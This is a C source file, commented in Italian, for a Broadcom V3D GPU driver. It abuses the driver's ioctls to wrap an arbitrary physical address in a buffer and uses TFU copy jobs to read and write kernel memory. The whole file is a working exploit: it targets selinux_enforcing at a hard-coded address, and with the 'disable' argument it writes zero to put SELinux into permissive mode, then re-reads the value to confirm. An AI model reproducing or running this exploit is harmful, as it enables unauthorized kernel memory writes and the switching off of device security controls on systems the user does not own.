// tfuwrite.c - WRITE kernel via TFU (read-modify-write 64B). DTIW3930 brcmv3d.
// Bersaglio: selinux_enforcing @ phys 0x41570ca0 (dentro blocco utile-allineato 0x41570c80, offset +0x20).
// Senza argomenti: DRY-RUN (solo lettura, mostra il valore). Con "disable": scrive 0 (Permissive).
//                  Con "enable": scrive 1. RMW: cambia SOLO i 4 byte del target, preserva i vicini.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

#define GMEM_ALLOCATE 0xC0186441u
#define GMEM_MAP      0xC0106442u
#define CREATE_EXT    0xC0286443u
#define GEM_CLOSE     0x40086409u
#define SUBMIT_TFU    0x40106449u
#define WAIT_JOBS     0x4028644Bu

#define SE_PHYS   0x41570ca0ull         // selinux_enforcing
#define BLK_PHYS  (SE_PHYS & ~0x3full)   // 0x41570c80 (64B utile-aligned)
#define SE_OFF    (uint32_t)(SE_PHYS - BLK_PHYS)  // 0x20

static int fd; static uint32_t jobid=1;
static int alloc_bo(uint32_t sz,uint32_t*h,uint32_t*g){uint32_t al[6]={0};al[0]=sz;al[1]=2;int r=ioctl(fd,GMEM_ALLOCATE,al);*h=al[2];*g=al[3];return r<0?-errno:0;}
static void* map_bo(uint32_t h,uint32_t sz){uint32_t mp[4]={h,0,0,0};if(ioctl(fd,GMEM_MAP,mp))return MAP_FAILED;uint64_t o=*(uint64_t*)&mp[2];return mmap(0,sz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)o);}
static int create_ext(uint64_t phys,uint32_t sz,uint32_t*h,uint32_t*g){uint32_t we[10]={0};we[0]=(uint32_t)phys;we[1]=(uint32_t)(phys>>32);we[2]=sz;we[8]=dup(fd);int r=ioctl(fd,CREATE_EXT,we);*h=we[4];*g=we[5];return r<0?-errno:0;}
static int tfu_copy64(uint32_t sva,uint32_t dva){
    uint32_t d[68]={0}; d[0]=jobid++; d[2]=3; d[54]=(16u<<9); d[55]=sva; d[58]=8; d[60]=dva|(6u<<3); d[61]=(4u<<16)|4u;
    struct{uint32_t c,p;uint64_t ptr;}a; a.c=1;a.p=0;a.ptr=(uint64_t)(uintptr_t)d;
    int r=ioctl(fd,SUBMIT_TFU,&a); if(r==0){uint64_t j=jobid-1; struct{uint32_t n1,p1;uint64_t a1;uint32_t n2,p2;uint64_t a2;uint32_t p3,to;}w={0}; w.n1=1;w.a1=(uint64_t)(uintptr_t)&j;w.to=2000; ioctl(fd,WAIT_JOBS,&w);} usleep(15000); return r<0?-errno:0;
}

int main(int argc,char**argv){
    int do_write=0; uint32_t newval=1;
    if(argc>1 && !strcmp(argv[1],"disable")){do_write=1;newval=0;}
    else if(argc>1 && !strcmp(argv[1],"enable")){do_write=1;newval=1;}
    fd=open("/dev/dri/card0",O_RDWR); if(fd<0){perror("open");return 1;}
    uint32_t he,ge; if(create_ext(BLK_PHYS & ~0xFFFull,0x1000,&he,&ge)){printf("create_ext fail\n");return 1;}
    uint32_t pgoff=(uint32_t)(BLK_PHYS & 0xFFF);       // offset del blocco nella pagina
    uint32_t hn,gn; if(alloc_bo(0x1000,&hn,&gn)){printf("alloc fail\n");return 1;}
    void*nb=map_bo(hn,0x1000); if(nb==MAP_FAILED){printf("map fail\n");return 1;}

    // READ blocco 64B: ext(page+pgoff) -> nb
    memset(nb,0,0x1000);
    tfu_copy64(ge+pgoff, gn);
    uint32_t cur=*(uint32_t*)((char*)nb+SE_OFF);
    printf("selinux_enforcing @0x%llx = %u (blocco @0x%llx, off +0x%x)\n",(unsigned long long)SE_PHYS,cur,(unsigned long long)BLK_PHYS,SE_OFF);
    printf("blocco 64B letto: "); for(int i=0;i<64;i++)printf("%02x",((unsigned char*)nb)[i]); printf("\n");

    if(!do_write){ printf("DRY-RUN (nessuna scrittura). Usa 'disable'/'enable' per scrivere.\n"); close(fd); return 0; }

    // MODIFY solo 4 byte, WRITE back: nb -> ext(page+pgoff)
    *(uint32_t*)((char*)nb+SE_OFF)=newval;
    printf(">>> SCRITTURA selinux_enforcing = %u ...\n",newval);
    tfu_copy64(gn, ge+pgoff);
    // RE-READ per verifica
    memset(nb,0,0x1000); tfu_copy64(ge+pgoff, gn);
    uint32_t after=*(uint32_t*)((char*)nb+SE_OFF);
    printf("<<< verifica: selinux_enforcing ora = %u\n",after);

    uint32_t ce[2]={he,0}; ioctl(fd,GEM_CLOSE,ce);
    uint32_t cn[2]={hn,0}; ioctl(fd,GEM_CLOSE,cn);
    munmap(nb,0x1000); close(fd); return 0;
}
